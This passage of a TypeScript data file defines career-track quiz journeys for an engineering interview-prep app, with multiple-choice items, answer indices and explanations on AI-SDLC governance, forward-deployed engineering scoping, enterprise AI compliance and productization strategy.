              "Define explicit Risk Tiers: Green (docs/tests/scaffolding), Yellow (standard services with CI + peer review), Red (PCI/auth/crypto requiring Staff+ sign-off & threat check)",
              "Let every engineer decide privately",
              "Only allow AI on intern projects",
            ],
            correctIndex: 1,
            explanation:
              "Explicit risk tiers let teams capture immediate speed on low-risk work while giving Security deterministic human oversight on crown-jewel systems.",
            staffTakeaway:
              "Pair risk tiers with an enterprise ZDR gateway + pre-commit secret scanning + SBOM license checks.",
          },
        ],
      },
      {
        id: "j-sdlc-l7-3",
        journeyId: "journey-aisdlc-principal-governance",
        order: 3,
        title: "Executive Deadlock Scenario",
        subtitle: "Resolve a cross-org standoff without formal authority",
        type: "incident_case",
        xpReward: 85,
        estimatedMinutes: 7,
        storyIntro:
          "A respected Staff Engineer on Payments refuses to adopt the new AI-SDLC harness, calling it 'a shortcut that ruins craftsmanship.'",
        quizItems: [
          {
            id: "gov-inc1",
            category: "Influence Without Authority",
            question:
              "As Principal Engineer, how do you engage a skeptical Staff Engineer productively?",
            options: [
              "Escalate immediately to their VP to force compliance",
              "Listen deeply to their legitimate quality concerns, invite them to co-design the Red-zone ArchUnit/TDD guardrails and eval criteria, and let lighthouse team data speak",
              "Mock their skepticism in Slack",
              "Exclude Payments from all platform standards forever",
            ],
            correctIndex: 1,
            explanation:
              "Skeptical Staff engineers often spot real failure modes first. Turning their high bar into the team's deterministic CI guardrails converts a blocker into your strongest champion.",
            staffTakeaway:
              "In Staff+ behavioral interviews, co-opting skeptics through shared quality standards is a hallmark L7 signal.",
          },
        ],
      },
      {
        id: "j-sdlc-l7-4",
        journeyId: "journey-aisdlc-principal-governance",
        order: 4,
        title: "Boss Defense: 90-Day Regulated AI Rollout",
        subtitle: "Present your Principal Strategy RFC to CTO & CISO in Mock Studio",
        type: "boss_mock",
        xpReward: 120,
        estimatedMinutes: 25,
        storyIntro:
          "Step into the executive room and defend your 90-day SOC2/PCI AI-SDLC rollout.",
        linkedQuestionId: "aisdlc-adv-rfc-org-rollout",
        bossTitle: "CTO & CISO Executive Panel",
        bossRole: "Principal Strategy Defense",
        bossTaunt:
          "We need 2x delivery velocity AND zero PCI audit findings. Walk us through your exact 90-day plan and kill-switch metrics.",
        quizItems: [
          {
            id: "gov-boss1",
            category: "Boss Defense",
            question:
              "Why should every Principal rollout RFC include an explicit kill-switch / pause threshold?",
            options: [
              "It shows you expect the project to fail",
              "It builds immediate executive & Security trust by pre-committing to objective safety triggers (e.g., pause expansion if CFR rises >10% or any secret leak occurs)",
              "It is required by TypeScript",
              "It avoids writing unit tests",
            ],
            correctIndex: 1,
            explanation:
              "Pre-defining measurable guardrails and pause criteria turns emotional debates into objective, reversible engineering experiments.",
            staffTakeaway:
              "One-way vs. two-way door framing + explicit rollback triggers is pure Principal gold.",
          },
        ],
      },
    ],
  },

  // =========================================================================
  // PILLAR 5: FORWARD DEPLOYED ENGINEER / FDE (3 JOURNEYS: L5 -> L6 -> L7)
  // =========================================================================
  {
    id: "journey-fde-senior-decomp",
    track: "fde",
    tier: "senior",
    tierLabel: "Senior L5",
    title: "Palantir Decomposition & Rapid Learning Rounds",
    subtitle:
      "MECE problem trees, 4-week V1 scoping, unfamiliar DSL debugging, and frontline adoption",
    theme: "rose",
    emoji: "🛰️",
    sourceInspiration: "Palantir Delta • a16z FDE Playbook",
    description:
      "Master the two signature FDE interview formats: turning chaotic executive problems into 4-week V1 wins (Decomp) and absorbing unfamiliar customer codebases under pressure (Learning).",
    storySetting:
      "40 hospitals hit an 18% spike in medication errors across Epic & Cerner, while a legacy query adapter silently drops 30% of Monday telemetry.",
    trophyName: "Field Decomposition Specialist",
    stages: [
      {
        id: "j-fde-s1",
        journeyId: "journey-fde-senior-decomp",
        order: 1,
        title: "Deep-Dive: Palantir Decomp & 5-Phase Lifecycle",
        subtitle:
          "Master the 6-Step Decomp Rubric and a16z's 5-Phase FDE Lifecycle",
        type: "lesson",
        xpReward: 45,
        estimatedMinutes: 10,
        storyIntro:
          "Learn how Forward Deployed Engineers convert vague operational pain into measurable 4-week vertical slices.",
        lessonId: "lesson-fde-palantir-decomp-lifecycle",
        linkedQuestionId: "fde-int-palantir-decomp-hospital",
      },
      {
        id: "j-fde-s2",
        journeyId: "journey-fde-senior-decomp",
        order: 2,
        title: "Decomp & Learning Round Drill",
        subtitle:
          "Spot boiling-the-ocean traps and silent legacy API bugs",
        type: "concept_drill",
        xpReward: 60,
        estimatedMinutes: 6,
        storyIntro:
          "Calibrate your instincts for Palantir Decomp scoping and rapid Learning Round debugging.",
        quizItems: [
          {
            id: "fde-c1",
            category: "Palantir Decomp",
            question:
              "A Hospital CMO demands an 'AI platform unifying all 12 clinical databases across 40 hospitals in Q1.' What is the strongest first FDE move?",
            options: [
              "Propose a 6-month centralized data lake migration across all 12 systems before shipping UI",
              "Decompose medication errors MECE across the clinical shift workflow, pick the highest-leverage wedge, and scope a 4-week V1 across the 2 critical feeds at 2 pilot hospitals",
              "Build a passive read-only executive dashboard on synthetic CSV fixtures",
              "Deploy an autonomous LLM to auto-edit prescriptions without clinician sign-off",
            ],
            correctIndex: 1,
            explanation:
              "Decomp rewards ruthless vertical slicing: clarify the frontline workflow, isolate the highest-severity bottleneck, and prove measurable KPI reduction in 4 weeks before expanding.",
            staffTakeaway:
              "Always pair V1 scope with explicit non-goals and an objective exit gate (e.g., >=30% drop in high-risk discrepancies) to unlock V2.",
          },
          {
            id: "fde-c2",
            category: "Learning Round",
            codeSnippet: `while (true) {\n  const res = await api.post("/query", { dsl, page, limit: 100 });\n  rows.push(...res.rows);\n  if (res.rows.length < 100) break;\n  page++;\n}`,
            question:
              "In an undocumented customer API Learning Round, why can `if (res.rows.length < 100) break;` silently drop 30% of records?",
            options: [
              "JavaScript arrays cannot hold 100 items",
              "Legacy/rate-capped APIs often return partial pages (<100 rows) while `hasMore` or `nextCursor` is still present—plus HTTP 200 error envelopes can return empty arrays",
              "The `page++` runs asynchronously",
              "POST requests never support pagination",
            ],
            correctIndex: 1,
            explanation:
              "Stopping based on page size breaks whenever servers apply per-batch time budgets, filter records post-query, or cap response bytes. Always paginate on explicit `nextCursor`/`hasMore` with loop detection.",
            staffTakeaway:
              "Inspect live response shapes and validate payloads with strict runtime schemas (Zod/Pydantic) so HTTP 200 error envelopes never look like valid empty pages.",
          },
        ],
      },
      {
        id: "j-fde-s3",
        journeyId: "journey-fde-senior-decomp",
        order: 3,
        title: "Clinician Adoption Failure Incident",
        subtitle:
          "Fix why nurses bypass your 95%-accurate medication alert system",
        type: "incident_case",
        xpReward: 75,
        estimatedMinutes: 6,
        storyIntro:
          "Pilot deployment shipped on time, yet shift logs show nurses overriding 82% of alerts and scanning spare laminated barcodes.",
        quizItems: [
          {
            id: "fde-inc1",
            category: "Adoption & Change Mgmt",
            question:
              "You discover nurses bypass alerts because they open a separate web portal requiring 4 extra clicks while Wing B Wi-Fi drops. What should your FDE team change first?",
            options: [
              "Send a memo ordering nurses to stop overriding alerts",
              "Embed prioritized alerts directly inside the existing EHR verification workflow with 1-click actions that eliminate manual lookup work, and raise alert precision threshold",
              "Add 15 more low-severity warning popups",
              "Retrain the model for 3 months without changing the workflow",
            ],
            correctIndex: 1,
            explanation:
              "FDEs treat adoption friction as a first-class engineering bug. Meeting operators inside their existing tool and saving them time eliminates workarounds.",
            staffTakeaway:
              "Never ship a standalone portal when you can embed directly into the operator's daily decision surface and reduce click count.",
          },
        ],
      },
      {
        id: "j-fde-s4",
        journeyId: "journey-fde-senior-decomp",
        order: 4,
        title: "Boss Defense: 40-Hospital Medication Decomp",
        subtitle:
          "Defend your 4-week V1 Decomp & adoption plan in Mock Studio",
        type: "boss_mock",
        xpReward: 100,
        estimatedMinutes: 20,
        storyIntro:
          "Walk a Clinical Ops VP and Staff Palantir FDE through your MECE tree, 4-week V1, and Epic/Cerner trade-offs.",
        linkedQuestionId: "fde-int-palantir-decomp-hospital",
        bossTitle: "VP of Clinical Operations & Staff FDE",
        bossRole: "Palantir Decomp Panel",
        bossTaunt:
          "40 hospitals, Epic and Cerner don't agree on drug codes, and clinicians ignore alerts. How do you move a real safety metric in 4 weeks?",
        quizItems: [
          {
            id: "fde-boss1",
            category: "Boss Defense",
            question:
              "When scoping a 4-week V1 across Epic (28 sites) and Cerner (12 sites), why include 1 Epic and 1 Cerner hospital in the pilot instead of 2 Epic hospitals?",
            options: [
              "To double UI styling work",
              "To force canonical RxNorm/entity-resolution mapping across BOTH EHR dialects immediately so V2 rollout doesn't hit a hidden Cerner rewrite",
              "Because Cerner is faster than Epic",
              "To avoid HIPAA compliance",
            ],
            correctIndex: 1,
            explanation:
              "Selecting 1 Epic + 1 Cerner pilot hospital stress-tests your canonical Ontology and dirty-data normalization early while keeping rollout footprint tiny.",
            staffTakeaway:
              "Smart pilot selection maximizes architectural learning per unit of deployment risk.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-fde-staff-enterprise-ai",
    track: "fde",
    tier: "staff",
    tierLabel: "Staff L6",
    title: "Enterprise AI Deployment, Dirty Data & Production Hardening",
    subtitle:
      "a16z's 5-layer agentic stack, SAP/mainframe reconciliation, air-gapped VPCs, and customer golden evals",
    theme: "rose",
    emoji: "🏗️",
    sourceInspiration: "OpenAI • Anthropic • a16z Enterprise AI",
    description:
      "Bridge the brutal gap between a 91% GenAI notebook pilot and regulated Fortune 50 production with messy ERP streams and air-gapped VPC compliance.",
    storySetting:
      "Take a Fortune 50 insurer's claims pilot into an air-gapped HIPAA VPC, while unifying 3 SAP ERPs and late-arriving mainframe CSVs.",
    trophyName: "Enterprise AI Field Architect",
    stages: [
      {
        id: "j-fde-l6-1",
        journeyId: "journey-fde-staff-enterprise-ai",
        order: 1,
        title: "Deep-Dive: Enterprise AI FDE Stack",
        subtitle:
          "Master a16z's 5-layer stack, VPC air-gaps, golden evals, and HITL routing",
        type: "lesson",
        xpReward: 50,
        estimatedMinutes: 11,
        storyIntro:
          "Learn why model intelligence is only 15% of an enterprise AI FDE deployment—and how to harden the other 85%.",
        lessonId: "lesson-fde-enterprise-ai-architecture",
        linkedQuestionId: "fde-adv-openai-anthropic-enterprise-ai",
      },
      {
        id: "j-fde-l6-2",
        journeyId: "journey-fde-staff-enterprise-ai",
        order: 2,
        title: "Air-Gapped AI & Golden Eval Drill",
        subtitle:
          "Solve VPC isolation, ACL cache leaks, and rate-limit fallbacks",
        type: "concept_drill",
        xpReward: 65,
        estimatedMinutes: 6,
        storyIntro:
          "Catch the exact failure modes that turn a clean pilot into a production incident at Fortune 50 customers.",
        quizItems: [
          {
            id: "fde-l6-c1",
            category: "Enterprise AI Compliance",
            question:
              "An insurer's compliance board rejects your GenAI claims assistant citing PHI exposure and cross-department leakage in semantic caching. What fixes BOTH?",
            options: [
              "Ask employees not to paste sensitive claims",
              "Run inference via PrivateLink/VPC-hosted endpoints with ZDR + CMEK KMS + zero public egress, pre-filter retrieval ACLs, and key semantic caches by `(policyVersion, deptAclHash)`",
              "Increase temperature to 0.0",
              "Disable logging completely",
            ],
            correctIndex: 1,
            explanation:
              "Air-gapped/HIPAA readiness requires network-level private inference + ZDR/CMEK + immutable audit trails, plus strict ACL isolation in both vector search and caching.",
            staffTakeaway:
              "Never share a global semantic cache across users with different document or tenant permissions.",
          },
          {
            id: "fde-l6-c2",
            category: "Customer Evals & 429s",
            question:
              "Why did a 91% notebook pilot drop to 68% in Week 1 of production, and how do you protect SLAs during month-end 429 TPM spikes?",
            options: [
              "Increase retry count to 50 in a tight loop",
              "Clean pilot samples hid OCR/multi-plan edge cases; build a 200-case SME Golden Eval Suite upfront, split interactive vs batch priority lanes, enable prefix caching, and degrade gracefully to secondary capacity or HITL",
              "Switch to synthetic benchmarks like MMLU",
              "Turn off human review to speed up throughput",
            ],
            correctIndex: 1,
            explanation:
              "Generic benchmarks miss real enterprise edge cases. SME-curated golden evals + priority lanes + graceful degradation keep regulated workflows reliable under burst load.",
            staffTakeaway:
              "Build the customer golden eval set in Week 2 with domain SMEs—never after launch.",
          },
        ],
      },
      {
        id: "j-fde-l6-3",
        journeyId: "journey-fde-staff-enterprise-ai",
        order: 3,
        title: "Late Mainframe CSV Clobber Incident",
        subtitle:
          "Stop a 3-hour-late batch CSV from wiping out real-time Kafka warehouse scans",
        type: "incident_case",
        xpReward: 80,
        estimatedMinutes: 7,
        storyIntro:
          "At 05:15 AM, the delayed 02:00 AM mainframe SFTP CSV dropped and overwrote 3 hours of real-time Kafka inventory scans.",
        linkedQuestionId: "fde-adv-legacy-erp-integration",
        quizItems: [
          {
            id: "fde-l6-inc1",
            category: "Dirty Data Reconciliation",
            question:
              "How do you integrate nightly mainframe CSV snapshots (which arrive late with retroactive fixes) alongside real-time Kafka scans without overwriting newer physical movements?",
            options: [
              "Run a blind `UPSERT` whenever the CSV file arrives",
              "Anchor each mainframe snapshot at its `snapshot_effective_ts` and layer only Kafka deltas where `scan_ts > snapshot_effective_ts`, preserving `sku_xref` lineage and quarantining malformed rows",
              "Drop all Kafka events between midnight and 6 AM",
              "Query live SAP OLTP tables on every UI page load",
            ],
            correctIndex: 1,
            explanation:
              "Separating watermarked baseline snapshots from post-cutoff stream events makes late arrivals deterministic and replayable while protecting SAP OLTP systems.",
            staffTakeaway:
              "Always store raw regional SKU/plant crosswalks (`sku_xref`) so write-backs route cleanly back to the originating SAP instance.",
          },
        ],
      },
      {
        id: "j-fde-l6-4",
        journeyId: "journey-fde-staff-enterprise-ai",
        order: 4,
        title: "Boss Defense: Fortune 50 Air-Gapped GenAI",
        subtitle:
          "Defend your HIPAA VPC GenAI & ERP integration design in Mock Studio",
        type: "boss_mock",
        xpReward: 115,
        estimatedMinutes: 25,
        storyIntro:
          "Face an Enterprise CISO and Applied AI Lead probing air-gapped security, golden evals, and month-end resilience.",
        linkedQuestionId: "fde-adv-openai-anthropic-enterprise-ai",
        bossTitle: "Enterprise CISO & Applied AI Lead",
        bossRole: "OpenAI / Anthropic FDE Panel",
        bossTaunt:
          "91% in a notebook is cute. Show me how your system survives our air-gapped HIPAA VPC, SAP rate limits, and a state insurance audit 6 months later.",
        quizItems: [
          {
            id: "fde-l6-boss1",
            category: "Boss Defense",
            question:
              "During a state audit 6 months later, what exact lineage must every AI claims decision record store?",
            options: [
              "Only the final text paragraph shown to the adjuster",
              "Immutable audit trail: claim input hash, retrieved policy doc IDs & version, prompt/eval version, model digest, confidence score, and the human adjuster's final override/sign-off",
              "Just the HTTP status code",
              "The raw GPU temperature logs",
            ],
            correctIndex: 1,
            explanation:
              "Regulated enterprises require end-to-end decision provenance linking policy version, retrieved evidence, model/prompt version, and human accountability.",
            staffTakeaway:
              "Treat audit lineage and policy-version tagging as Day-1 schema requirements, not post-launch afterthoughts.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-fde-principal-productization",
    track: "fde",
    tier: "principal",
    tierLabel: "Principal L7+",
    title: "FDE Strategy: Productization Loop & Executive Alignment",
    subtitle:
      "Escaping the consulting trap, generalizing customer forks into core primitives, and C-suite governance",
    theme: "rose",
    emoji: "🧭",
    sourceInspiration: "Palantir Delta • a16z • Pragmatic Engineer",
    description:
      "Operate at Principal FDE level: transform bespoke customer work into durable platform leverage while aligning Core Product, Sales, and C-suite sponsors.",
    storySetting:
      "18 FDEs maintain 14 divergent forks, gross margin fell 14%, and Sales wants a bespoke fork by Friday for a $4M bank deal.",
    trophyName: "Principal FDE Strategist",
    stages: [
      {
        id: "j-fde-l7-1",
        journeyId: "journey-fde-principal-productization",
        order: 1,
        title: "Deep-Dive: The Two-Way Product Loop",
        subtitle:
          "Master FDE economics, the Rule of 2–3, and escaping the consulting trap",
        type: "lesson",
        xpReward: 55,
        estimatedMinutes: 10,
        storyIntro:
          "Learn why FDE teams trade margin today solely to discover reusable Core Platform moat tomorrow.",
        lessonId: "lesson-fde-principal-productization",
        linkedQuestionId: "fde-adv-rfc-productization-vs-consulting",
      },
      {
        id: "j-fde-l7-2",
        journeyId: "journey-fde-principal-productization",
        order: 2,
        title: "Productization & Leverage Drill",
        subtitle:
          "Balance field speed against premature abstraction and fork debt",
        type: "concept_drill",
        xpReward: 70,
        estimatedMinutes: 6,
        storyIntro:
          "Test your Principal judgment on generalization timing, Extension SDKs, and leverage metrics.",
        quizItems: [
          {
            id: "fde-l7-c1",
            category: "Two-Way Product Loop",
            question:
              "When should an FDE pattern discovered at Customer A be promoted into a Core Platform primitive?",
            options: [
              "Immediately after Customer A mentions it in discovery",
              "After 2–3 customers expose the same underlying primitive, co-designed via a joint Core+FDE RFC with a scheduled SLA to migrate Customer A off their edge code",
              "Never—FDEs and Core Product should remain completely isolated",
              "Only by copy-pasting Customer A's repo branch",
            ],
            correctIndex: 1,
            explanation:
              "Waiting for 2–3 signals prevents building the wrong generic abstraction, while mandatory fork retirement ensures early customers actually move onto Core.",
            staffTakeaway:
              "Track 'fork deprecation completion' alongside new primitive launches—otherwise legacy branches linger forever.",
          },
          {
            id: "fde-l7-c2",
            category: "FDE Economics",
            question:
              "Which metric best proves an FDE org is building software leverage rather than operating as an embedded consulting shop?",
            options: [
              "Total custom Python files maintained per client",
              "Compressing Time-to-Value for Customer N+1 (e.g. 8 weeks -> 10 days), high % Core primitive reuse, and keeping FDE maintenance load <20%",
              "Maximum headcount embedded per account after 2 years",
              "Number of bespoke forks created per quarter",
            ],
            correctIndex: 1,
            explanation:
              "Compounding platform leverage compresses deployment time for each subsequent customer while keeping support overhead bounded.",
            staffTakeaway:
              "Pair productization KPIs with gross margin recovery so Finance, Core Product, and FDE share the exact same scorecard.",
          },
        ],
      },
      {
        id: "j-fde-l7-3",
        journeyId: "journey-fde-principal-productization",
        order: 3,
        title: "The $4M Bespoke Bank Deal Trap",
        subtitle:
          "Deliver a commercial enterprise win without forking the Core repo",
        type: "incident_case",
        xpReward: 85,
        estimatedMinutes: 7,
        storyIntro:
          "Enterprise Sales promises a $4M bank prospect a custom single-tenant core modification by Friday unless you propose a cleaner path.",
        quizItems: [
          {
            id: "fde-l7-inc1",
            category: "Commercial Guardrails",
            question:
              "How does a Principal FDE respond to Sales demanding a hardcoded single-tenant core fork to close a $4M bank deal?",
            options: [
              "Hardcode the bank's org table directly inside Core's main branch to close fast",
              "Isolate the bank-specific workflow behind a versioned Extension SDK / webhook boundary priced into a time-boxed SOW, with a contractual path onto Q3 Core GA",
              "Refuse to talk to Sales and walk away from the $4M deal",
              "Clone the entire Core monorepo into `repo-bank-v2`",
            ],
            correctIndex: 1,
            explanation:
              "Separating the business requirement from core-fork implementation lets you win the $4M enterprise contract without poisoning Core upgrades for all other tenants.",
            staffTakeaway:
              "Never say 'no' without offering a clean, isolated Extension boundary that protects Core upgrade velocity.",
          },
        ],
      },
      {
        id: "j-fde-l7-4",
        journeyId: "journey-fde-principal-productization",
        order: 4,
        title: "Boss Defense: Principal FDE RFC",
        subtitle:
          "Defend your Two-Way Product Loop RFC to VP Product & CRO in Mock Studio",
        type: "boss_mock",
        xpReward: 120,
        estimatedMinutes: 25,
        storyIntro:
          "Step into the executive review and align Core Product, FDE, and Revenue around platform leverage.",
        linkedQuestionId: "fde-adv-rfc-productization-vs-consulting",
        bossTitle: "VP Product & Chief Revenue Officer",
        bossRole: "Principal FDE Executive Panel",
        bossTaunt:
          "Gross margin fell 14%, Core refuses your PRs, and Sales needs this $4M deal signed Friday. Why does your RFC fix all three?",
        quizItems: [
          {
            id: "fde-l7-boss1",
            category: "Boss Defense",
            question:
              "What structural governance mechanism keeps Core Product and FDE aligned on graduating field discoveries every quarter?",
            options: [
              "Letting FDEs merge undocumented hacks directly into Core",
              "Pairing joint Core+FDE Staff 'Graduation Captains' backed by dedicated quarterly roadmap capacity and a 90-day sunset SLA for legacy edge forks",
              "Requiring CEO approval for every helper function",
              "Eliminating the FDE team completely",
            ],
            correctIndex: 1,
            explanation:
              "Allocating explicit joint capacity and sunsetting old forks aligns incentives so Core gains field-validated primitives and FDE sheds maintenance debt.",
            staffTakeaway:
              "Architecture follows incentives—fund fork retirement explicitly or it never happens.",
          },
        ],
      },
    ],
  },
];

export const JOURNEY_MAP: Record<string, Journey> = JOURNEYS.reduce(
  (acc, j) => {
    acc[j.id] = j;
    return acc;
  },
  {} as Record<string, Journey>
);
